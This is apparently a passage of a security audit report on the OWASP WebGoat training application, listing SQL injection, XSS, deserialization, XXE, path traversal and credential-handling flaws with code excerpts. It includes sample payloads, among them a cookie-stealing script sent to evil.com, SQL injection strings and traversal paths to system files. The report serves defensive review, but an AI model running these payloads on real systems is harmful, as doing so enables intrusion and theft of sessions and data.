- **Explanation**: The `login_count` user-supplied parameter is embedded directly into the HTML response without any output encoding or sanitization. An attacker can supply a value such as `<script>alert(document.cookie)</script>` as the `login_count` parameter. When `Integer.parseInt()` fails, the raw value is reflected in the response body. The same pattern repeats at lines 82, 90, 97, and 104 where `queryString` (which contains the unsanitized `accountName`) is also reflected. This allows an attacker to execute arbitrary JavaScript in the context of a victim's browser, potentially stealing session cookies or performing actions on behalf of the user.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [CRITICAL] SQL Injection via String Concatenation in Query

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java`:49
- **CWE**: CWE-89
- **Evidence**:
```java
      String query =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";
```
- **Explanation**: The `name` and `auth_tan` request parameters are directly concatenated into the SQL query string without any sanitization or use of parameterized queries. An attacker can inject arbitrary SQL through either parameter (e.g., `' OR '1'='1`), allowing them to bypass authentication checks, extract all employee records, or execute additional SQL statements against the database.

---

### [HIGH] Reflected Cross-Site Scripting (XSS) via Exception Message

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java`:89
- **CWE**: CWE-79
- **Evidence**:
```java
      } catch (SQLException e) {
        return failed(this)
            .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
            .build();
      }
```
- **Explanation**: The `SQLException` message is embedded directly into an HTML response without any output encoding. Because the SQL query is injectable, an attacker can craft input that causes a database error message containing their payload (e.g., via `EXTRACTVALUE` or `UPDATEXML` in MySQL, or `CAST` errors in PostgreSQL). The error message is then rendered as raw HTML in the browser, enabling reflected XSS. The same issue exists at line 95 for the generic `Exception` catch block.

---

### [MEDIUM] Stored XSS via Unescaped Database Content in HTML Table

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java`:118
- **CWE**: CWE-79
- **Evidence**:
```java
          table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: Database values are inserted directly into HTML table cells without any output encoding. If an attacker can influence database content (e.g., by inserting a record with a name like `<script>alert(1)</script>` through a prior injection or another application feature), the payload will execute in the browser of any user who views the query results. This is a stored XSS vector.

---

### [MEDIUM] SQL Injection in Log Function

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java`:138
- **CWE**: CWE-89
- **Evidence**:
```java
      String logQuery =
          "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";
```
- **Explanation**: Although the `log` method replaces single quotes with double quotes on line 132 (`action = action.replace('\'', '"')`), this is an insufficient defense. The `action` parameter originates from the already-injectable `query` string (line 61: `log(connection, query)`), which contains user-controlled input. Depending on the database and encoding, the quote replacement can be bypassed (e.g., using backslash escaping, multibyte character attacks, or if the database interprets `"` as a string delimiter). This allows an attacker to inject additional SQL into the `INSERT` statement, potentially corrupting the access log or performing destructive operations.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [CRITICAL] SQL Injection via String Concatenation

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-55`
- **CWE**: CWE-89
- **Evidence**:
```java
    String queryInjection =
        "SELECT * FROM employees WHERE last_name = '"
            + name
            + "' AND auth_tan = '"
            + auth_tan
            + "'";
```
- **Explanation**: The `name` and `auth_tan` parameters, which originate directly from user-supplied HTTP request parameters (line 44), are concatenated into a SQL query string without any sanitization or use of parameterized queries. An attacker can inject arbitrary SQL commands by crafting malicious input (e.g., `name` = `' OR 1=1; UPDATE employees SET salary=999999 WHERE '1'='1`). This allows full compromise of the database — reading, modifying, or deleting data, and potentially executing OS commands depending on the database configuration.

---

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via SQL Error Message

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:87`
- **CWE**: CWE-79
- **Evidence**:
```java
        return failed(this)
            .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
            .build();
```
- **Explanation**: When a `SQLException` is thrown (which an attacker can deliberately trigger via the SQL injection), the exception message is embedded directly into an HTML response without any encoding or sanitization. SQL error messages often echo back parts of the malformed query, which includes the attacker's input. An attacker can craft input that causes an error message containing JavaScript (e.g., `<script>alert(1)</script>`), which would then execute in the victim's browser. This enables session hijacking, credential theft, or actions performed on behalf of the user.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Unsafe Deserialization via XStream

- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream();
xstream.setClassLoader(Contact.class.getClassLoader());
xstream.alias("contact", ContactImpl.class);
xstream.ignoreUnknownElements();
Contact contact = null;

try {
  if (!StringUtils.isEmpty(payload)) {
    payload =
        payload
            .replace("+", "")
            .replace("\r", "")
            .replace("\n", "")
            .replace("> ", ">")
            .replace(" <", "<");
  }
  contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: An `XStream` instance is created with no security framework configured (no `XStream.addPermission()` or `allowTypes()` calls) and directly deserializes user-supplied XML from the `payload` request parameter. An attacker can supply a crafted XML payload that instantiates arbitrary classes on the classpath, leading to Remote Code Execution (RCE). This is the well-known XStream deserialization vulnerability class (e.g., CVE-2013-7285 and successors). The minimal string sanitization (removing whitespace around angle brackets) does not prevent exploitation.

### [MEDIUM] Information Disclosure via Exception Message Reflection

- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:44`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception ex) {
  return failed(this).feedback("vulnerable-components.close").output(ex.getMessage()).build();
}
```
- **Explanation**: The raw exception message from the deserialization failure is returned directly to the user in the HTTP response. This can leak internal class names, file paths, library versions, and stack trace details that aid an attacker in crafting more targeted exploitation payloads (e.g., identifying available gadget classes on the classpath).

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected Cross-Site Scripting (XSS)

- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
cart.append("<p>We have charged credit card:" + field1 + "<br />");
```
and subsequently returned in the response:
```java
return failed(this).feedback("xss-reflected-5a-failure").output(cart.toString()).build();
```
- **Explanation**: The `field1` request parameter is directly concatenated into the `cart` string without any output encoding or sanitization. This string is then included in the HTTP response via `.output(cart.toString())`. An attacker can craft a URL with a malicious payload in the `field1` parameter (e.g., `<script>document.location='http://evil.com/?c='+document.cookie</script>`). When a victim visits this URL, the script executes in their browser, allowing the attacker to steal session cookies, perform actions on behalf of the user, or redirect them to a malicious site.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [MEDIUM] Path Traversal via Unsanitized Username in File Path Construction

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:56`
- **CWE**: CWE-22
- **Evidence**:
```java
File targetDirectory = new File(webGoatHomeDirectory, "/XXE/" + user.getUsername());
```
- **Explanation**: The `user.getUsername()` value is concatenated directly into a file path without any sanitization or validation. If an attacker can control or influence their username (e.g., through a registration flow that permits characters like `../`), they can perform directory traversal. For example, a username of `../../etc` would cause the application to create directories and write a `secret.txt` file outside the intended `webGoatHomeDirectory/XXE/` scope. This could lead to arbitrary file creation on the filesystem, potentially overwriting critical files or planting content for further exploitation.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) Injection via Conditional Security Bypass

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68`
- **CWE**: CWE-611
- **Evidence**:
```java
  protected Comment parseXml(String xml, boolean securityEnabled)
      throws XMLStreamException, JAXBException {
    var jc = JAXBContext.newInstance(Comment.class);
    var xif = XMLInputFactory.newInstance();

    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
  }
```
- **Explanation**: The `parseXml` method conditionally applies XXE protection properties based on the `securityEnabled` boolean parameter. When `securityEnabled` is `false`, the `XMLInputFactory` is created without disabling external entity processing (`XMLConstants.ACCESS_EXTERNAL_DTD` and `XMLConstants.ACCESS_EXTERNAL_SCHEMA` are not set). If an attacker can influence the `securityEnabled` parameter (e.g., via user input or application logic flaws) or if the application calls this method with `false`, they can inject malicious XML with external entity references to read local files, perform Server-Side Request Forgery (SSRF), or cause Denial of Service. Even though this is part of a training application (WebGoat), the code pattern itself represents a vulnerable implementation where security controls are optional and bypassable.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [MEDIUM] Information Disclosure via Stack Trace Exposure

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
      } catch (Exception e) {
        String error = ExceptionUtils.getStackTrace(e);
        attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
      }
```
- **Explanation**: When XML parsing fails (e.g., due to a malformed XXE payload), the full Java stack trace is captured via `ExceptionUtils.getStackTrace(e)` and returned directly to the user in the HTTP response. Stack traces can reveal internal class names, file paths, library versions, and application logic details that assist an attacker in reconnaissance and crafting more targeted exploits. An attacker can intentionally send malformed XML to trigger exceptions and harvest this internal information.

### [MEDIUM] Verbose Error Output Facilitates XXE Exploitation

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:67`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
        attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
```
- **Explanation**: The `.output(error)` call includes the full exception details in the response body. In the context of an XXE lesson, this verbose error feedback allows an attacker to perform error-based XXE extraction — crafting XML payloads that trigger specific parser errors whose messages contain data exfiltrated from external entities or internal resources. Even outside the educational context, this pattern leaks implementation details useful for exploitation.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [MEDIUM] Information Disclosure via Stack Trace Exposure

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```java
      } catch (Exception e) {
        error = ExceptionUtils.getStackTrace(e);
      }
      return failed(this).output(error).build();
```
- **Explanation**: When XML parsing or comment processing fails, the full Java stack trace is captured via `ExceptionUtils.getStackTrace(e)` and returned directly to the client in the HTTP response. An attacker can trigger exceptions with crafted input to extract internal application details such as class names, library versions, file system paths, and internal logic flow. This information significantly aids in reconnaissance for further targeted attacks.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path Traversal in File Upload via Unsanitized Filename

- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: The `multipartFile.getOriginalFilename()` value is taken directly from the client-supplied upload request and resolved against the destination directory without any sanitization. An attacker can supply a filename containing path-traversal sequences (e.g., `../../../../etc/cron.d/malicious` or `../../../path/to/other/user/important.txt`). The `Path.resolve()` method will happily traverse upward when the argument contains `..` segments, allowing the attacker to:

1. **Overwrite arbitrary files** on the server (since `Files.deleteIfExists` is called first, then `Files.copy`), potentially achieving remote code execution by overwriting configuration files, scripts, or application JARs.
2. **Write files into other users' upload directories**, bypassing the per-user directory isolation.

The fix is to sanitize the filename (e.g., using `Paths.get(filename).getFileName()` to strip directory components) or validate that the resolved path remains within `destinationDir`.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [HIGH] Path Traversal via Unrestricted Static File Serving

- **File**: `src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-22
- **Evidence**:
```java
registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: The `/files/**` resource handler maps directly to a filesystem directory (`file:///`) using a configurable base path (`fileLocation`) without any path canonicalization or traversal protection. An attacker can use sequences like `../` in the URL (e.g., `/files/../../../etc/passwd`) to escape the intended `fileLocation` directory and read arbitrary files from the server's filesystem. While Spring's `ResourceHttpRequestHandler` includes some built-in path traversal mitigations, these can be bypassed with URL-encoded sequences (e.g., `%2e%2e%2f`) or other encoding tricks depending on the servlet container and Spring version. This exposes sensitive files such as configuration files, credentials, or application source code.

Additionally, the `fileLocation` value is injected from the property `webwolf.fileserver.location` (line 20–21). If an attacker can influence this property (e.g., via environment variable injection or a compromised configuration source), they could redirect the resource handler to serve an entirely different directory on the filesystem.

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [CRITICAL] CSRF Protection Disabled Globally
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is disabled for the entire application. An attacker can craft a malicious page that, when visited by an authenticated WebWolf user, performs state-changing requests (e.g., `POST /files`, `POST /requests`) on behalf of the victim without their knowledge or consent. Since the application also has form-based login and OAuth2 login, any authenticated session is vulnerable to cross-site request forgery attacks.

### [HIGH] Use of NoOpPasswordEncoder (Plaintext Password Storage)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85-86`
- **CWE**: CWE-327
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` stores and compares passwords in plaintext with no hashing or salting. If the database or any storage layer is compromised, all user passwords are immediately exposed. Additionally, passwords may be transmitted or logged in cleartext. This violates secure password storage practices and makes credential stuffing and offline brute-force attacks trivial once any data leak occurs.

### [MEDIUM] Unauthenticated File Upload and File Access Endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37-44`
- **CWE**: CWE-306
- **Evidence**:
```java
auth.requestMatchers(
        HttpMethod.GET,
        "/fileupload/**",
        "/files/**",
        "/landing/**",
        "/PasswordReset/**")
    .permitAll();
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: The file upload page (`/fileupload/**`), file retrieval (`/files/**`), and file creation (`POST /files`) are all accessible without authentication. Combined with CSRF being disabled, an unauthenticated attacker can upload arbitrary files to the server and retrieve stored files. This could be exploited for hosting malicious content (phishing pages, malware), or for filling disk space (denial of service). The `POST /requests` endpoint being unauthenticated also allows anonymous abuse.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

### [HIGH] Plaintext Password Storage

- **File**: `src/main/java/org/owasp/webgoat/webwolf/user/UserService.java:31`
- **CWE**: CWE-256
- **Evidence**:
```java
  public void addUser(final String username, final String password) {
    userRepository.save(new WebWolfUser(username, password));
  }
```
- **Explanation**: The `addUser` method stores the user's password directly into the `WebWolfUser` entity without applying any hashing or encoding (e.g., via a `PasswordEncoder`). This implies that passwords are persisted in plaintext in the database. If an attacker gains read access to the database (e.g., via SQL injection or a backup leak), all user credentials are immediately compromised. Additionally, this prevents the use of secure authentication mechanisms that rely on salted hashes.

## src/main/resources/application-webgoat.properties

### [HIGH] Hardcoded Keystore Password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The SSL keystore password has a hardcoded default value of `password`. If the environment variable `WEBGOAT_KEYSTORE_PASSWORD` is not set, the application will use this weak, publicly known password to protect the keystore. An attacker who gains read access to the keystore file can easily decrypt it to steal the private key, enabling Man-in-the-Middle attacks or decryption of past traffic.

### [MEDIUM] Exposure of Sensitive Actuator Endpoints
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The application exposes the `env` and `configprops` actuator endpoints. These endpoints reveal detailed environment information, including system properties, environment variables, and configuration properties. This often leaks sensitive data such as database credentials, API keys, and internal network configuration to unauthenticated or unauthorized users.

### [MEDIUM] Verbose Stack Trace Information Disclosure
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: The application is configured to always include stack traces in error responses. When an exception occurs, the full stack trace is returned to the client. This leaks internal implementation details, such as class names, method names, and file paths, which can assist an attacker in identifying further vulnerabilities or crafting targeted exploits.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [MEDIUM] Hardcoded Credentials in Client-Side Code
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```javascript
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password `"bm5nhSkxCXZkKRy4"` is hardcoded directly in client-side JavaScript. Any user can view the page source or intercept the request to extract these credentials, gaining unauthorized access to the application.

---

### [MEDIUM] Sensitive Tokens Stored in localStorage
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-922
- **Evidence**:
```javascript
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: JWT access and refresh tokens are stored in `localStorage`, which is accessible to any JavaScript running on the page. If an XSS vulnerability exists anywhere on the site, an attacker can exfiltrate both tokens via `localStorage.getItem()`, enabling full session hijacking and token replay.

---

### [LOW] Refresh Token Sent in Request Body While Access Token in Header (Inconsistent Token Handling)
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:30-35`
- **CWE**: CWE-522
- **Evidence**:
```javascript
headers: {
    'Authorization': 'Bearer ' + localStorage.getItem('access_token')
},
type: 'POST',
url: 'JWT/refresh/newToken',
data: JSON.stringify({refresh_token: localStorage.getItem('refresh_token')})
```
- **Explanation**: The access token is sent via the `Authorization` header (as noted in the dev comment to avoid access logs), but the refresh token is sent in the request body. If request bodies are logged (e.g., by a reverse proxy, WAF, or debugging middleware), the refresh token could be exposed in logs, allowing an attacker to mint new access tokens indefinitely.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM-Based Cross-Site Scripting (XSS) via `.html()` on Server Response

- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:173`
- **CWE**: CWE-79
- **Evidence**:
```javascript
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)
},

renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
},
```
- **Explanation**: The `feedback` and `output` values originate from the server's AJAX response (`data.feedback`, `data.output` in `onSuccessResponse`). They are passed through `removeSlashesFromJSON` (which only strips backslashes) and then injected directly into the DOM using jQuery's `.html()` method. If the server response contains user-controlled data (e.g., reflected input from a form submission) that includes malicious HTML/JavaScript (such as `<img onerror=alert(1)>` or `<script>` tags), it will be executed in the victim's browser. An attacker who can influence the server response content — for example, through a stored XSS payload in a profile field or through a reflected parameter in the attack form — can achieve arbitrary JavaScript execution in the context of the WebGoat application.

---

### [MEDIUM] DOM-Based XSS via Unescaped Parameter in `showTestParam`

- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:216`
- **CWE**: CWE-79
- **Evidence**:
```javascript
showTestParam: function (param) {
    this.$el.find('.lesson-content').html('test:' + param);
},
```
- **Explanation**: The `param` argument is concatenated directly into an HTML string and injected via `.html()` without any sanitization or escaping. If `param` is derived from user-controllable input (e.g., a URL parameter, form field, or any external data source), an attacker can inject arbitrary HTML/JavaScript. For example, calling `showTestParam('<img src=x onerror=alert(document.cookie)>')` would execute the script in the page context.

---

### [MEDIUM] DOM-Based XSS via Unsanitized Model Content in `render`

- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:47`
- **CWE**: CWE-79
- **Evidence**:
```javascript
render: function () {
    this.$el.find('.lesson-content').html(this.model.get('content'));
```
- **Explanation**: The `content` property from the Backbone model is rendered directly into the DOM using `.html()`. If the model's `content` attribute is populated from server data that includes user-controlled or attacker-influenced content (e.g., a lesson description containing stored XSS), the malicious payload will execute. This is particularly dangerous if any lesson content can be influenced by a lower-privileged user or if the server-side data source is not properly sanitized.
